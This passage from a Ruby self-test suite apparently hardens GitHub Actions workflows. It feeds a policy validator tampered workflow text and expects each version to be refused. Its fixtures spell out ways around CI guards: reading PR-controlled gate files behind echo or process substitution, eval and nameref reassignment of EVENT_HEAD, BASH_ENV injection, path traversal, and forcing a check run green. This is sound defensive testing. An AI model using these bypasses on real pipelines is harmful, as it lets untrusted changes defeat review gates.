    surface = File.join(tmp, ".github/workflows/surface-mirror-check.yml")
    surface_original = File.read(surface)
    hostile.call("drift step tampered against its frozen form", surface, surface_original, "          code=0\n", "          code=1\n", step: DRIFT_STEP)
    prev_drift_run = DRIFT_FROZEN_GUARD.fetch("run").gsub(/^(?=.)/, "          ")
    next_drift_run = DRIFT_FROZEN_GUARD_NEXT.fetch("run").gsub(/^(?=.)/, "          ")
    if surface_original.include?(next_drift_run)
      surface_next = surface_original
      surface_prev = surface_original.sub(next_drift_run, prev_drift_run)
    elsif surface_original.include?(prev_drift_run)
      surface_prev = surface_original
      surface_next = surface_original.sub(prev_drift_run, next_drift_run)
    else
      fail_policy("self-test: surface-mirror-check.yml carries neither DRIFT_FROZEN_GUARD nor DRIFT_FROZEN_GUARD_NEXT")
    end
    fixture_changed!("DRIFT_FROZEN_GUARD_NEXT vs DRIFT_FROZEN_GUARD", surface_prev, surface_next)
    File.write(surface, surface_prev)
    validate_repo(tmp, announce: false)
    File.write(surface, surface_next)
    validate_repo(tmp, announce: false)
    hostile.call("drift next step with exit-1 placeholder remedy removed", surface, surface_next,
                 "with a placeholder such as '(surface: <s>)' in claude/ or hooks/", "with a placeholder in claude/ or hooks/", step: DRIFT_STEP)
    hostile.call("drift next step with exit-2 unreadable-source clause removed", surface, surface_next,
                 "either a mirrored source could not be read (wiring defect), ", "", step: DRIFT_STEP)
    File.write(surface, surface_original)
    # Runtime bash verification of DRIFT_FROZEN_GUARD_NEXT (HA#597 AC-1..AC-3): exit 0, 1, 2, 3
    # plus stop-commands fencing over forged stdout and stderr workflow commands.
    Dir.mktmpdir("hatsu-drift-guard-next") do |dir|
      FileUtils.mkdir_p(File.join(dir, ".trusted/scripts"))
      drift_stub = File.join(dir, ".trusted/scripts/surface_mirror_check.sh")
      link_stub = File.join(dir, ".trusted/scripts/surface_link_check.sh")
      File.write(drift_stub, "#!/bin/sh\nprintf '%s\\n' \"${TEST_DRIFT_OUT:-stub drift exit ${TEST_DRIFT_EXIT}}\"\nif [ -n \"${TEST_DRIFT_ERR:-}\" ]; then printf '%s\\n' \"${TEST_DRIFT_ERR}\" >&2; fi\nexit \"${TEST_DRIFT_EXIT}\"\n")
      File.write(link_stub, "#!/bin/sh\nexit 0\n")
      {
        "0" => [true, ["surfaces/ matches a fresh generation.", "every relative link under surfaces/ resolves."]],
        "1" => [false, ["concrete generated marker", "(surface: <s>)", "surfaces/ has drifted"]],
        "2" => [false, ["mirrored source could not be read (wiring defect)", "v0.31.0", "refused the invocation"]],
        "3" => [false, ["no nen binary reached the check step"]]
      }.each do |code, (want_ok, phrases)|
        env = {
          "PATH" => ENV.fetch("PATH"),
          "PINNED_REF" => "v0.31.0",
          "NEN_BIN" => "/bin/true",
          "TEST_DRIFT_EXIT" => code,
          "TEST_DRIFT_OUT" => "::warning::forged-stdout-#{code}",
          "TEST_DRIFT_ERR" => "::error::forged-stderr-#{code}"
        }
        out, status = Open3.capture2e(env, "bash", "--noprofile", "--norc", "-eo", "pipefail", "-c",
                                     DRIFT_FROZEN_GUARD_NEXT.fetch("run"), chdir: dir, unsetenv_others: true)
        fence = out.match(/^::stop-commands::(stop_[0-9a-f]{32})\n(.*?)\n::\1::$/m)
        fenced = fence && fence[2].include?("::warning::forged-stdout-#{code}") && fence[2].include?("::error::forged-stderr-#{code}")
        if status.success? != want_ok || !fenced || phrases.any? { |phrase| !out.include?(phrase) }
          fail_policy("self-test: DRIFT_FROZEN_GUARD_NEXT exit #{code} produced unexpected result (ok=#{status.success?}, fenced=#{!!fenced}):\n#{out}")
        end
      end
    end
    # The digest step's closing echo is fatal in every workflow (zheref/hatsu#289 item 3, both steps landed): the
    # old non-fatal echo is refused as a shape change, in each workflow that carries the step.
    old_echo = "          echo \"nen: $(\"$NEN_BIN\" --version) at $NEN_BIN\"\n"
    fatal_echo = "          nen_version=\"$(\"$NEN_BIN\" --version)\" || { echo \"::error::the bootstrapped nen binary matches its sha256 but does not run (--version failed).\"; exit 1; }\n          echo \"nen: ${nen_version} at $NEN_BIN\"\n"
    NEN_DIGEST_STEPS.each_key do |name|
      file = File.join(tmp, ".github/workflows/#{name}")
      text = File.read(file)
      # #496 registers the next canon form before the live workflow carries it; Tenkai's rendered pr-readiness omits it.
      next if (name == CANON_LINT_WORKFLOW || name == "pr-readiness.yml") && !text.include?("      - name: #{NEN_DIGEST_STEP}\n")
      fail_policy("self-test: #{name} does not carry the fatal digest echo") unless text.include?(fatal_echo)
      File.write(file, text.sub(fatal_echo, old_echo))
      expect_rejected("digest step with the non-fatal --version echo (#{name})", /#{Regexp.escape(NEN_DIGEST_STEPS.fetch(name).first)}" run must be exactly the frozen form/) { validate_repo(tmp) }
      File.write(file, text)
    end
    File.write(extra, "name: first\nname: second\non:\n  pull_request_target:\njobs: {}\n")
    # The list branch itself: a later form passes silently; two failing forms refuse with the last one named.
    passing = live_drift
    expect_rejected("an empty form list", /admits no form/) { require_frozen_step(passing, [], "self-test empty list") }
    require_frozen_step(passing, [DRIFT_FROZEN_GUARD.merge("shell" => "sh"), DRIFT_FROZEN_GUARD, DRIFT_FROZEN_GUARD_NEXT], "self-test second form passes")
    expect_rejected("two failing forms", /shell must be/) { require_frozen_step(passing, [DRIFT_FROZEN_GUARD.merge("run" => "x"), DRIFT_FROZEN_GUARD.merge("shell" => "sh")], "self-test two failing forms") }

    # THE SUBSTRING BYPASS, covered by fixture because a text match is not a data
    # -flow check. The trusted path still appears -- in a COMMENT -- while the
    # executable line reads the PR's own copy. An `include?` guard passes this.
    FileUtils.rm(extra)
    surface_original = File.read(surface)
    pin_step = TRUSTED_PIN_STEP
    # No comment holds the edit, whatever quoting precedes it: an ANSI-C string
    # with an escaped quote, or a heredoc whose body holds an apostrophe, set
    # before a comment that names the trusted path (Nobunaga, hanten on #136).
    pin_read = %Q{          ref="$(jq -r '.dependency.pinned_ref // empty' .trusted/nen/contract.json)"\n}
    fail_policy("self-test: surface-mirror-check.yml's pin read is not where these cases expect it") unless surface_original.scan(pin_read).length == 1
    {
      "an ANSI-C string with an escaped quote" => %Q{          echo $'it\\'s' # .trusted/nen/contract.json\n},
      "a heredoc whose body holds an apostrophe" =>
        %Q{          cat <<'NOTE' >/dev/null\n          it's the trusted read below\n          NOTE\n          # it reads .trusted/nen/contract.json\n}
    }.each do |label, lines|
      edited = fixture_sub("pin read after #{label}", surface_original.sub(pin_read) { lines + pin_read },
                           ".trusted/nen/contract.json", "attacker.trusted/nen/contract.json", step: pin_step)
      next if edited.include?(pin_read.sub(".trusted/", "attacker.trusted/"))
      fail_policy("self-test: after #{label}, fixture_sub edited a comment instead of the pin read")
    end
    hostile.call("pin read from the PR checkout with the trusted path in a comment", surface, surface_original,
      %Q{ref="$(jq -r '.dependency.pinned_ref // empty' .trusted/nen/contract.json)"},
      %Q{# sourced from .trusted/nen/contract.json\n          ref="$(jq -r '.dependency.pinned_ref // empty' nen/contract.json)"}, step: pin_step)

    # The same rule for the gates file, which selects REVIEWER IDENTITIES: an
    # unprefixed read is the PR choosing the gate that judges it.
    hostile.call("gates file read from the PR checkout", surface, surface_original,
      %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"},
      %Q{          cat nen/gates.json\n          echo "ref=$ref" >> "$GITHUB_OUTPUT"}, step: pin_step)

    # The widened trigger policy is still a CLOSED set, and this fixture is what
    # makes that true rather than asserted. `check_suite` is the specific event
    # that looks reasonable and is not admitted: its payload has no
    # `github.event.pull_request`, so the byte-compared SAME_REPO_GUARD above
    # would evaluate to null and the job would not be guarded as intended.
    hostile.call("workflow triggered by a non-admitted privileged event", surface, surface_original,
      "  pull_request_target:", "  check_suite:\n    types: [completed]\n  pull_request_target:")

    # A workflow may not quietly GAIN an admitted trigger either -- the set is
    # compared against its declared map, not merely against the allowlist.
    hostile.call("workflow gaining an undeclared admitted trigger", surface, surface_original,
      "  pull_request_target:", "  pull_request_review:\n    types: [submitted]\n  pull_request_target:")

    # THE DIAGNOSTIC EXEMPTION MUST BE SCOPED TO ITS OWN COMMAND. The reviewer's
    # own example: an earlier `echo` on the same shell line must not suppress
    # validation of a LATER command that really does read the PR's file.
    hostile.call("read hidden behind an earlier echo on the same line", surface, surface_original,
      %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"},
      %Q{          echo ok; cat nen/gates.json\n          echo "ref=$ref" >> "$GITHUB_OUTPUT"}, step: pin_step)

    # The same, separated by `&&` rather than `;`.
    hostile.call("read hidden behind an earlier echo joined by &&", surface, surface_original,
      %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"},
      %Q{          echo ok && jq . nen/contract.json\n          echo "ref=$ref" >> "$GITHUB_OUTPUT"}, step: pin_step)

    # A COMMAND SUBSTITUTION INSIDE `echo` IS A READ. The reviewer's example: the
    # segment begins with `echo`, so a command-word test exempts it, while the
    # substitution really does read the PR's contract and emit its value as the
    # pin.
    hostile.call("read inside a command substitution within a diagnostic", surface, surface_original,
      %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"},
      %Q{          echo "ref=$(jq -r .dependency.pinned_ref nen/contract.json)"\n          echo "ref=$ref" >> "$GITHUB_OUTPUT"}, step: pin_step)

    # PROCESS SUBSTITUTION RUNS A COMMAND AND CARRIES NO `$`. `echo > >(cat
    # nen/gates.json)` begins with `echo`, contains neither `$(` nor a backtick,
    # and reads the PR-controlled gates file in a subshell.
    hostile.call("read through an output process substitution in a diagnostic", surface, surface_original,
      %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"},
      %Q{          echo > >(cat nen/gates.json)\n          echo "ref=$ref" >> "$GITHUB_OUTPUT"}, step: pin_step)

    hostile.call("read through an input process substitution in a diagnostic", surface, surface_original,
      %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"},
      %Q{          echo hi < <(cat nen/contract.json)\n          echo "ref=$ref" >> "$GITHUB_OUTPUT"}, step: pin_step)

    # A BARE `&` IS A COMMAND SEPARATOR. `echo ok & cat nen/gates.json` runs
    # `cat`; splitting only on `&&` left the whole line reading as one `echo`.
    hostile.call("read after a bare & separator in a diagnostic", surface, surface_original,
      %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"},
      %Q{          echo ok & cat nen/gates.json\n          echo "ref=$ref" >> "$GITHUB_OUTPUT"}, step: pin_step)

    # A `cd` behind a keyword is still a `cd`. This is why the rule is now a word
    # test rather than a position test.
    hostile.call("cd behind an if keyword", surface, surface_original,
      %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"},
      %Q{          if cd evil; then echo x; fi\n          echo "ref=$ref" >> "$GITHUB_OUTPUT"}, step: pin_step)

    # `working-directory` moves the cwd DECLARATIVELY and was unchecked entirely.
    hostile.call("step-level working-directory", surface, surface_original,
      "      - name: Surface-mirror drift check",
      "      - name: Surface-mirror drift check\n        working-directory: evil", step: "Surface-mirror drift check")

    # PLAIN REDIRECTION READS THE FILE without running any sub-command, so a
    # construct list built only from substitutions missed it.
    hostile.call("read through plain input redirection in a diagnostic", surface, surface_original,
      %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"},
      %Q{          echo < nen/gates.json\n          echo "ref=$ref" >> "$GITHUB_OUTPUT"}, step: pin_step)

    # A SIBLING DIRECTORY IS NOT THE TRUSTED CHECKOUT. `attacker.trusted/` ends
    # with `.trusted/`, which a suffix test accepted. fixture_sub skips any
    # mention of the path in a comment and edits the pin step's own read.
    hostile.call("pin read from a sibling directory ending in .trusted", surface, surface_original,
      ".trusted/nen/contract.json", "attacker.trusted/nen/contract.json", step: pin_step,
      reason: %r{reads attacker\.trusted/nen/contract\.json outside the trusted checkout})

    # Nor is a traversal out of it.
    hostile.call("pin read through a traversal out of the trusted checkout", surface, surface_original,
      ".trusted/nen/contract.json", "../.trusted/nen/contract.json", step: pin_step,
      reason: %r{reads \.\./\.trusted/nen/contract\.json outside the trusted checkout})

    # A STEP MAY NOT MOVE THE WORKING DIRECTORY. Every trusted-path check above is
    # lexical and relative; a `cd` into a PR-controlled directory defeats all of
    # them while still matching TRUSTED_PREFIX.
    hostile.call("step that changes the working directory", surface, surface_original,
      %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"},
      %Q{          cd "$RUNNER_TEMP"\n          echo "ref=$ref" >> "$GITHUB_OUTPUT"}, step: pin_step)

    # `pull_request_review_thread` is a WEBHOOK event, not an Actions trigger. A
    # workflow naming it cannot register, so the allowlist must refuse it.
    hostile.call("workflow naming the non-existent pull_request_review_thread trigger", surface, surface_original,
      "  pull_request_target:", "  pull_request_review_thread:\n    types: [resolved, unresolved]\n  pull_request_target:")

    # THE EXACT-HEAD CHECK RUN IS FROZEN AT BOTH ENDS (Phinks QA-18, hanten on
    # #135): each of these passed the pattern checks before.
    finish_step = "Finish check on the exact PR head"
    hostile.call("exact-head check finished green whatever the job's status (QA-18)", surface, surface_original,
      "            *) conclusion=failure ;;\n", "            *) conclusion=success ;;\n", step: finish_step)
    hostile.call("exact-head check finished green when cancelled (QA-18)", surface, surface_original,
      "            cancelled) conclusion=cancelled ;;\n", "            cancelled) conclusion=success ;;\n", step: finish_step)
    hostile.call("exact-head check created already completed and green (QA-18)", surface, surface_original,
      "-f status=in_progress", "-f status=completed -f conclusion=success", step: "Start check on the exact PR head")
    File.write(surface, surface_original)

    # --- concurrency / timeout-minutes / draft-skip / paths (2026-09-20) -----

    hostile.call("job missing timeout-minutes", plugin, original, /^    timeout-minutes: \d+\n/, "")
    hostile.call("guard workflow with cancel-in-progress: false", plugin, original, "cancel-in-progress: true", "cancel-in-progress: false")
    hostile.call("guard workflow with no cancel-in-progress at all", plugin, original, /\n\s*cancel-in-progress: true\n/, "\n")

    # BOTH SHAPES ARE ACCEPTED (two-step landing, see ALLOWED_JOB_GUARDS), and
    # so is either shape's OWN `types:` line, INDEPENDENTLY of which shape
    # THIS checkout's live plugin-bump-check.yml happens to carry. The two
    # fixture lines used to be hardcoded to the HARDENED literal -- so on a
    # base-shaped live file (no `ready_for_review` yet) neither `.sub` below
    # ever matched (`.sub` returns the receiver UNCHANGED when the pattern is
    # absent), and every "must pass" assertion that followed silently
    # revalidated whichever shape was already live instead of exercising the
    # other one. Flagged by the automated reviewer on #96.
    #
    # Derive both lines from `original`'s OWN matched `types:` line instead,
    # so the fixtures below are built from whatever shape is actually live:
    types_match = original.match(/^    types: \[(.*)\]\n/)
    fail_policy("#{plugin} has no matchable `types:` line to derive fixtures from") unless types_match
    live_types = types_match[1].split(",").map(&:strip)
    plugin_base_types_line     = "    types: [#{(live_types - ["ready_for_review"]).join(", ")}]"
    plugin_hardened_types_line = "    types: [#{(live_types | ["ready_for_review"]).join(", ")}]"

    fail_policy("#{plugin} has no matchable `if:` line to derive fixtures from") unless original.match?(/^    if: .*\n/)
    base_if  = original.sub(/^    if: .*\n/, "    if: #{SAME_REPO_GUARD}\n")
    draft_if = original.sub(/^    if: .*\n/, "    if: #{DRAFT_SKIP_GUARD}\n")

    # Four positive fixtures, each pinned to an EXACT shape regardless of
    # which one `original` itself carries: for each pairing, at most one of
    # the two `.sub` calls below actually needs to fire (the one that moves
    # the live shape to the target shape), and the other is already a no-op
    # because the live shape already matches the target -- either way the
    # written file ends up in exactly the shape the comment names.
    File.write(plugin, base_if.sub(plugin_hardened_types_line, plugin_base_types_line))
    validate_repo(tmp, announce: false) # base types + bare guard: must pass

    File.write(plugin, draft_if.sub(plugin_base_types_line, plugin_hardened_types_line))
    validate_repo(tmp, announce: false) # hardened types + draft-skip guard: must pass

    File.write(plugin, base_if.sub(plugin_base_types_line, plugin_hardened_types_line))
    validate_repo(tmp, announce: false) # hardened types + bare guard (mix): must pass

    File.write(plugin, draft_if.sub(plugin_hardened_types_line, plugin_base_types_line))
    validate_repo(tmp, announce: false) # base types + draft-skip guard (mix): must pass

    # THE NEGATIVE COUNTERPART: an undeclared FOREIGN type gaining a seat in
    # the array must still be refused in EITHER shape. Built the same
    # shape-independent way -- a regex against whatever `types:` line is
    # currently live -- rather than against a hardcoded literal.
    foreign_types_line = "    types: [#{(live_types + ["labeled"]).join(", ")}]\n"
    hostile.call("pull_request_target types gains an undeclared foreign type", plugin, base_if, /^    types: \[.*\]\n/, foreign_types_line)

    File.write(plugin, original)

    # THE STRING-CONCATENATION BUG ITSELF, covered by fixture rather than only
    # by the comment above ALLOWED_JOB_GUARDS. Writing the draft conjunct so
    # it lands OUTSIDE the `${{ }}` expression must still be refused -- it is
    # not one of the two exact accepted strings, but a regex or suffix test in
    # place of the exact-string check could easily let it through.
    malformed_guard = "#{SAME_REPO_GUARD} && github.event.pull_request.draft == false"
    hostile.call("draft conjunct written outside the ${{ }} expression (string-concatenation bug)", plugin, original,
                 /^    if: .*\n/, "    if: #{malformed_guard}\n")

    paths_after_types = ->(match) { "#{match[0]}    paths: ['claude/**']\n" }
    hostile.call("plugin-bump-check gains a paths filter — it must judge every PR", plugin, original,
                 /^    types: \[.*\]\n/, paths_after_types)

    File.write(plugin, original)

    # `paths:` is FORBIDDEN on surface-mirror-check.yml (Hatsu 0.44.0,
    # zheref/hatsu#97): it is a REQUIRED context, and a required context that
    # never wakes for a PR whose diff misses every listed path is a PR that
    # cannot merge -- a deadlock, not a false negative. Gaining one back is
    # therefore rejected the same way plugin-bump-check.yml gaining one is.
    hostile.call("surface-mirror-check gains a paths filter — it must judge every PR", surface, surface_original,
                 /^    types: \[.*\]\n/, paths_after_types)

    File.write(surface, surface_original)

    # --- pr-readiness.yml: the frozen step shape (zheref/hatsu#160) ---------
    # The freshness step dropped, the verdict and Publish steps in their frozen
    # forms -- rendered from the constants, so this is the exact text step 2 copies.
    readiness = File.join(tmp, ".github/workflows/pr-readiness.yml")
    readiness_original = File.read(readiness)
    # Only the header -- triggers, permissions, the job's keys -- is the
    # checkout's own. EVERY step is rebuilt from Hatsu's frozen constants, never
    # read back, so a fixture can never inherit a drifted body from the
    # checkout, and the same fixtures run whichever admitted form the checkout
    # holds: Hatsu's own, or a process repository's tenkai rendering
    # (READINESS_RENDERED_STEPS, Copilot on HA-PR-#211), whose own fixtures
    # follow below.
    first_step_at = readiness_original.index("      - name: #{READINESS_FROZEN_STEPS.keys.first}\n")
    fail_policy("self-test: pr-readiness.yml has no #{READINESS_FROZEN_STEPS.keys.first.inspect} step") unless first_step_at
    # Its comment lines are dropped (zheref/hatsu#136), so no prose in the
    # header can hold a literal a fixture below edits. The header carries no
    # block scalar, which the parse comparison proves rather than assumes.
    readiness_header = readiness_original[0...first_step_at]
    readiness_prefix = readiness_header.lines.reject { |line| line.lstrip.start_with?("#") }.join
    unless fixture_view(Psych.parse(readiness_prefix)) == fixture_view(Psych.parse(readiness_header))
      fail_policy("self-test: dropping pr-readiness.yml's header comments changed what the header declares")
    end
    readiness_earlier = READINESS_FROZEN_STEPS.take_while { |name, _| name != READINESS_VERDICT_STEP }
                                              .map { |name, frozen| render_step(name, frozen) + "\n" }.join
    readiness_with = lambda do |verdict: READINESS_FROZEN_VERDICT, publish: READINESS_FROZEN_PUBLISH|
      readiness_prefix + readiness_earlier + render_step(READINESS_VERDICT_STEP, verdict) + "\n" + render_step(READINESS_PUBLISH_STEP, publish)
    end
    readiness_frozen = readiness_with.call
    pin_out = %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"\n}
    fail_policy("self-test: the pin step's GITHUB_OUTPUT line is not where the env-write fixtures expect it") unless readiness_frozen.scan(pin_out).length == 1
    File.write(readiness, readiness_frozen)
    validate_repo(tmp, announce: false)
    fail_policy("self-test: trusted readiness JSON reader is missing") unless File.file?(File.join(root, "scripts/readiness_ci_verdict.mts"))
    readiness_next = readiness_with.call(verdict: READINESS_FROZEN_VERDICT_NEXT)
    File.write(readiness, readiness_next)
    validate_repo(tmp, announce: false)
    changed_next = readiness_with.call(verdict: READINESS_FROZEN_VERDICT_NEXT.merge(
      "run" => "node scripts/readiness_ci_verdict.mts"
    ))
    fixture_changed!("readiness JSON reader from untrusted checkout", readiness_next, changed_next)
    File.write(readiness, changed_next)
    expect_rejected("readiness JSON reader from untrusted checkout") { validate_repo(tmp) }
    File.write(readiness, readiness_frozen)
    verdict_run = READINESS_FROZEN_VERDICT.fetch("run")
    publish_run = READINESS_FROZEN_PUBLISH.fetch("run")
    with_run = ->(run) { readiness_with.call(verdict: READINESS_FROZEN_VERDICT.merge("run" => run)) }
    # Lines inserted right after `set -uo pipefail`, the verdict run's first line.
    inserted = ->(lines) { with_run.call(verdict_run.sub("set -uo pipefail\n", "set -uo pipefail\n#{lines}\n")) }
    verdict_env = READINESS_FROZEN_VERDICT.fetch("env")
    unpinned = %Q{"$NEN" pr ready "$PR" --gh-repo "$REPO" --gates "$PWD/.trusted/nen/gates.json"}
    unflagged_run = verdict_run.sub(%Q{ \\\n  --exclude-check readiness \\\n  --require-head "$EVENT_HEAD"}, "")
    fail_policy("self-test: could not drop the pinning flags from the frozen verdict") if unflagged_run == verdict_run
    # EACH FIXTURE CARRIES ITS BASE, and one that changes nothing but comments
    # against it is a BROKEN FIXTURE (fixture_changed!, zheref/hatsu#136): a
    # `sub` that silently matched nothing would otherwise re-test the accepted
    # shape and report a refusal it never exercised.
    {
      # The old shape, now refused: the freshness step back between the verdict
      # and Publish, and the old unpinned verdict (below, "without --require-head").
      "readiness with the old freshness step restored" =>
        [readiness_frozen, readiness_with.call.sub("\n      - name: #{READINESS_PUBLISH_STEP}\n",
          "\n" + render_step("Confirm the verdict still describes the event head", { "id" => "fresh", "shell" => "bash", "run" => "true" }) +
          "\n      - name: #{READINESS_PUBLISH_STEP}\n")],
      "readiness frozen shape without --require-head and --exclude-check" => [readiness_frozen, with_run.call(unflagged_run)],
      "readiness frozen shape with the flags only in a comment" =>
        [readiness_frozen, with_run.call(unflagged_run.sub("set -uo pipefail\n", %Q{set -uo pipefail\n# verdict pinned: --require-head "$EVENT_HEAD" --exclude-check readiness\n}))],
      "readiness frozen shape with the flags only in an echo" =>
        [readiness_frozen, with_run.call(unflagged_run.sub("set -uo pipefail\n", %Q{set -uo pipefail\necho 'pinned with --require-head "$EVENT_HEAD" and --exclude-check readiness'\n}))],
      "readiness frozen shape with the verdict body off by one byte" => [readiness_frozen, with_run.call(verdict_run.sub("${title:0:240}", "${title:0:2400}"))],
      "readiness frozen shape with a comment line inside the pr ready continuation" =>
        [readiness_frozen, with_run.call(verdict_run.sub(%Q{--explain \\\n}, %Q{--explain \\\n# a comment ends the call before its pinning flags\n}))],
      "readiness frozen shape excluding a check named readiness-x" => [readiness_frozen, with_run.call(verdict_run.sub("--exclude-check readiness", "--exclude-check readiness-x"))],
      "readiness frozen shape with an extra --exclude-check dropping a real check (N16)" =>
        [readiness_frozen, with_run.call(verdict_run.sub("--exclude-check readiness", "--exclude-check readiness --exclude-check plugin"))],
      "readiness frozen shape with --require-head twice (N12)" =>
        [readiness_frozen, with_run.call(verdict_run.sub(%Q{--require-head "$EVENT_HEAD"}, %Q{--require-head "$EVENT_HEAD" --require-head "$LIVE"}))],
      "readiness frozen shape with unicode quotes round EVENT_HEAD (N15)" =>
        [readiness_frozen, with_run.call(verdict_run.sub(%Q{--require-head "$EVENT_HEAD"}, %Q{--require-head “$EVENT_HEAD”}))],
      "readiness frozen shape whose sole call carries the flags in a trailing comment (N11b)" =>
        [readiness_frozen, with_run.call(unflagged_run.sub(%Q{2>&1)" || rc=$?}, %Q{2>&1)" || rc=$? # --require-head "$EVENT_HEAD" --exclude-check readiness}))],
      "readiness frozen shape without the exit-8 superseded arm" =>
        [readiness_frozen, with_run.call(verdict_run.sub(/^  8\)\n.*?^    ;;\n/m, ""))],
      "readiness frozen shape with a second, unpinned pr ready invocation" => [readiness_frozen, inserted.call(%Q{x="$(#{unpinned} 2>&1)"})],
      "readiness frozen shape overwriting explain via pr  ready (N01b)" => [readiness_frozen, inserted.call(%Q{explain="$("$NEN" pr  ready "$PR" --gh-repo "$REPO" --explain)"})],
      "readiness frozen shape with an unpinned call over a line continuation (N02)" => [readiness_frozen, inserted.call(%Q{x="$("$NEN" pr \\\nready "$PR")"})],
      "readiness frozen shape with pr \"ready\" (N03)" => [readiness_frozen, inserted.call(%Q{x="$("$NEN" pr "ready" "$PR")"})],
      "readiness frozen shape with pr $sub (N04)" => [readiness_frozen, inserted.call(%Q{sub=ready\nx="$("$NEN" pr $sub "$PR")"})],
      "readiness frozen shape with pr ready inside a function (N05)" => [readiness_frozen, inserted.call(%Q{f() { "$NEN" pr "$@"; }\nx="$(f ready "$PR")"})],
      "readiness frozen shape with pr ready assembled by eval (N06)" => [readiness_frozen, inserted.call(%Q{eval "x=\\$(\\"\\$NEN\\" pr re""ady \\"\\$PR\\")"})],
      "readiness frozen shape with pr ready under bash -c (N07)" => [readiness_frozen, inserted.call(%Q{x="$(bash -c '"$NEN" pr "re"ady "$PR"')"})],
      "readiness frozen shape with pr ready in a here-doc (N08)" => [readiness_frozen, inserted.call(%Q{x="$(bash <<'EOF'\n"$NEN" pr ready "$PR"\nEOF\n)"})],
      "readiness frozen shape with an echo wrapping the call (N09)" => [readiness_frozen, inserted.call(%Q{echo "$(#{unpinned})" > /tmp/v})],
      "readiness frozen shape overwriting explain via printf -v (N09b)" => [readiness_frozen, inserted.call(%Q{printf -v explain '%s' "$(#{unpinned} 2>&1)"})],
      "readiness frozen shape with a printf wrapping the call (N10)" => [readiness_frozen, inserted.call(%Q{printf '%s' "$(#{unpinned})" > /tmp/v})],
      "readiness frozen shape with the flags in an env prefix (N13)" => [readiness_frozen, inserted.call(%Q{X=' --require-head "$EVENT_HEAD" --exclude-check readiness ' #{unpinned} >/dev/null})],
      "readiness frozen shape with the flags in another argument (N14)" => [readiness_frozen, inserted.call(%Q{#{unpinned} --title ' --require-head "$EVENT_HEAD" --exclude-check readiness ' >/dev/null})],
      "readiness frozen shape reassigning EVENT_HEAD to the live head" => [readiness_frozen, inserted.call(%Q{EVENT_HEAD="$(gh api "repos/${REPO}/pulls/${PR}" --jq .head.sha)"})],
      "readiness frozen shape exporting a new EVENT_HEAD" => [readiness_frozen, inserted.call("export EVENT_HEAD=deadbeef")],
      "readiness frozen shape reassigning EVENT_HEAD through eval (E01)" => [readiness_frozen, inserted.call(%Q{eval "EVENT_HEAD=$LIVE"})],
      "readiness frozen shape reassigning EVENT_HEAD in a for loop (E02)" => [readiness_frozen, inserted.call(%Q{for EVENT_HEAD in "$LIVE"; do :; done})],
      "readiness frozen shape reassigning EVENT_HEAD as an array element (E03)" => [readiness_frozen, inserted.call(%Q{EVENT_HEAD[0]="$LIVE"})],
      "readiness frozen shape reassigning EVENT_HEAD by a quoted export (E04)" => [readiness_frozen, inserted.call(%Q{export "EVENT_HEAD=$LIVE"})],
      "readiness frozen shape reassigning EVENT_HEAD through a nameref (E05)" => [readiness_frozen, inserted.call(%Q{declare -n ref=EVENT_HEAD\nref="$LIVE"})],
      "readiness frozen shape reassigning EVENT_HEAD by printf -v (E06)" => [readiness_frozen, inserted.call(%Q{printf -v "EVENT_HEAD" '%s' "$LIVE"})],
      "readiness frozen shape reassigning EVENT_HEAD by sourcing a process substitution (E07)" => [readiness_frozen, inserted.call(%Q{source <(echo "EVENT_HEAD=$LIVE")})],
      "readiness frozen shape reassigning EVENT_HEAD by getopts (E08)" => [readiness_frozen, inserted.call("getopts a: EVENT_HEAD -a")],
      "readiness frozen shape reassigning EVENT_HEAD by let (E09)" => [readiness_frozen, inserted.call("let EVENT_HEAD=1")],
      "readiness frozen shape without EVENT_HEAD bound" =>
        [readiness_frozen, readiness_with.call(verdict: READINESS_FROZEN_VERDICT.merge("env" => verdict_env.reject { |key, _| key == "EVENT_HEAD" }))],
      "readiness frozen shape binding EVENT_HEAD to the live head" =>
        [readiness_frozen, readiness_with.call(verdict: READINESS_FROZEN_VERDICT.merge("env" => verdict_env.merge("EVENT_HEAD" => "${{ github.event.pull_request.head.ref }}")))],
      "readiness frozen shape with an extra verdict env key" =>
        [readiness_frozen, readiness_with.call(verdict: READINESS_FROZEN_VERDICT.merge("env" => verdict_env.merge("BASH_ENV" => "/tmp/x")))],
      "readiness frozen shape with the verdict under shell: sh" => [readiness_frozen, readiness_with.call(verdict: READINESS_FROZEN_VERDICT.merge("shell" => "sh"))],
      "readiness frozen shape with the verdict step id changed" => [readiness_frozen, readiness_with.call(verdict: READINESS_FROZEN_VERDICT.merge("id" => "verdict2"))],
      "readiness frozen shape with continue-on-error on the verdict" => [readiness_frozen, readiness_with.call(verdict: READINESS_FROZEN_VERDICT.merge("continue-on-error" => "true"))],
      "readiness frozen shape with working-directory on the verdict" => [readiness_frozen, readiness_with.call(verdict: READINESS_FROZEN_VERDICT.merge("working-directory" => "/tmp"))],
      "readiness frozen shape whose Publish still reads steps.fresh" =>
        [readiness_frozen, readiness_with.call(publish: READINESS_FROZEN_PUBLISH.merge("env" => READINESS_FROZEN_PUBLISH.fetch("env").merge("STALE" => "${{ steps.fresh.outputs.stale }}")))],
      "readiness frozen shape whose Publish still branches on STALE" =>
        [readiness_frozen, readiness_with.call(publish: READINESS_FROZEN_PUBLISH.merge("run" => publish_run.sub(%Q{gh api}, %Q{if [ "${STALE:-}" = "yes" ]; then title=superseded; fi\ngh api})))],
      "readiness frozen shape whose Publish runs only on success" =>
        [readiness_frozen, readiness_with.call(publish: READINESS_FROZEN_PUBLISH.merge("if" => "${{ success() }}"))],
      "readiness frozen shape with continue-on-error on Publish" =>
        [readiness_frozen, readiness_with.call(publish: READINESS_FROZEN_PUBLISH.merge("continue-on-error" => "true"))],
      "readiness frozen shape with a merge key in the verdict env (N24)" =>
        [readiness_frozen, readiness_frozen.sub("          EVENT_HEAD: ${{ github.event.pull_request.head.sha }}\n",
                                            "          EVENT_HEAD: ${{ github.event.pull_request.head.sha }}\n          <<: {BASH_ENV: /tmp/x}\n")],
